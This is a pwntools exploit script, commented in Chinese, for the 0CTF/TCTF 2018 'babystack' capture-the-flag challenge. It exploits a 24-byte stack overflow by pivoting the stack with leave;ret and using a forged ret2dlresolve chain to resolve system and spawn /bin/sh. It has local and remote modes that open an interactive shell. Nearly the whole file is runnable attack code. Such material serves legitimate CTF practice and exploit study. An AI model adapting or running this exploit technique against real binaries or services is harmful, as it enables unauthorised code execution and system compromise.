#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
babystack (0CTF/TCTF 2018 Quals) —— ret2dlresolve 利用脚本

二进制信息（已静态核验）:
  32 位 i386 ELF，非 PIE（基址 0x8048000），符号已剥离
  NX 开启（GNU_STACK RW，栈不可执行）、Partial RELRO（懒绑定）、无 canary
  仅导入 read / alarm，无 puts/printf —— 无法泄漏地址

漏洞:
  read(0, buf[0x28], 0x40)  40 字节缓冲读 64 字节 -> 24 字节栈溢出

利用思路（两段式）:
  阶段1  溢出 24 字节 -> 调用 read(0, STACK_ADDR, len(stage2)) 把第二段读入可写页高地址，
         然后经 leave;ret 把栈迁移过去执行第二段。
  阶段2  在可写页布置 ret2dlresolve 触发链 + 伪造的 Reloc/Sym/Str 结构，
         通过 _dl_runtime_resolve 把 system 解析出来并执行 system("/bin/sh")。

关键地址（与 readelf/objdump 核对一致）:
  read@plt = 0x8048300
  plt0     = 0x80482f0   (.plt 起始, 即 read@plt-0x10)
  jmprel   = 0x80482b0   (DT_JMPREL / .rel.plt)
  bss      = 0x804a020   (可写, 同 RW 页到 0x804b000 均可写)

运行:
  python3 exp_babystack.py            # 本地, 需要 32 位运行库
  python3 exp_babystack.py REMOTE     # 远程(预留, 带 PoW 求解)
"""

import sys

from pwn import *

context.binary = elf = ELF("./babystack")
context.arch = "i386"
context.log_level = "debug"          # 调试期保留, 打通后改 'info'

# ---------------------------------------------------------------------------
# 关键地址（与静态分析核对）
# ---------------------------------------------------------------------------
read_plt = elf.plt["read"]            # 0x8048300
bss      = elf.bss()                  # 0x804a020
plt0     = elf.get_section_by_name(".plt").header.sh_addr   # 0x80482f0
jmprel   = elf.dynamic_value_by_tag("DT_JMPREL")            # 0x80482b0

assert read_plt == 0x8048300, hex(read_plt)
assert bss      == 0x804a020, hex(bss)
assert plt0     == 0x80482f0, hex(plt0)
assert jmprel   == 0x80482b0, hex(jmprel)

log.info("read_plt = %#x", read_plt)
log.info("bss      = %#x", bss)
log.info("plt0     = %#x", plt0)
log.info("jmprel   = %#x", jmprel)

# ---------------------------------------------------------------------------
# 阶段2: 构造 ret2dlresolve 负载
# ---------------------------------------------------------------------------
# 关键: bss(0x804a020) 紧邻只读 RELRO 区(0x8049f08~0x804a000)，下方仅 32 字节可写。
#       若把栈迁到 bss，_dl_fixup 深层调用会把栈压进只读 RELRO 区而段错误。
#       因此把栈迁到可写页(0x804a000~0x804b000)的高地址，向下留足空间。
STACK_ADDR = bss + 0x800            # 0x804a820 栈迁移目标（向下 ~0x820 字节可写）
DATA_ADDR  = bss + 0x900            # 0x804a920 伪造结构放置地址（8 字节对齐）

dlresolve = Ret2dlresolvePayload(elf, symbol="system",
                                 args=["/bin/sh"], data_addr=DATA_ADDR)

rop = ROP(elf)
rop.ret2dlresolve(dlresolve)
chain = rop.chain()                  # 触发链: plt0 + reloc_arg + 假返回 + "/bin/sh" 地址

log.info("reloc_arg = %#x", dlresolve.reloc_index)
log.info("chain len = %d", len(chain))
log.info(rop.dump())

# 栈迁移 gadget: 漏洞函数结尾的 leave;ret（0x8048455）
leave_ret = 0x8048455

# stage2 布局: [pivot 填充][chain] ... pad ... [伪造 Reloc/Sym/Str + 字符串]
# 经 leave;ret 迁移后: eip=[STACK_ADDR+4]=plt0, esp=STACK_ADDR+8=reloc_arg
stage2  = p32(0) + chain
stage2 += b"\x90" * (DATA_ADDR - (STACK_ADDR + len(stage2)))
stage2 += dlresolve.payload

# ---------------------------------------------------------------------------
# 阶段1: 溢出 -> read(0, STACK_ADDR, len(stage2)) -> leave;ret 迁移栈
# ---------------------------------------------------------------------------
stage1  = b"A" * 40                  # 填满 buf[0x28]
stage1 += p32(STACK_ADDR)            # saved EBP = STACK_ADDR（迁移目标）
stage1 += p32(read_plt)              # 返回地址 = read@plt
stage1 += p32(leave_ret)             # read 返回后执行 leave;ret 完成栈迁移
stage1 += p32(0)                     # fd   = 0 (stdin)
stage1 += p32(STACK_ADDR)            # buf  = STACK_ADDR
stage1 += p32(len(stage2))           # size = len(stage2)

assert len(stage1) == 0x40, len(stage1)   # 正好 64 字节

# ---------------------------------------------------------------------------
# 交互
# ---------------------------------------------------------------------------
if len(sys.argv) > 1 and sys.argv[1] == "REMOTE":
    # 远程模式: python3 exp_babystack.py REMOTE <host> <port>
    # pwn.college ctf-archive 复刻题直接给 nc 连接信息，通常不带 PoW。
    # 若连的是原题包装类服务，需先 solve_pow.py 解出 4 字节 sol 再送。
    HOST = sys.argv[2] if len(sys.argv) > 2 else "127.0.0.1"
    PORT = int(sys.argv[3]) if len(sys.argv) > 3 else 1337
    io = remote(HOST, PORT)
else:
    io = process("./babystack")

io.send(stage1)
io.send(stage2)
io.interactive()
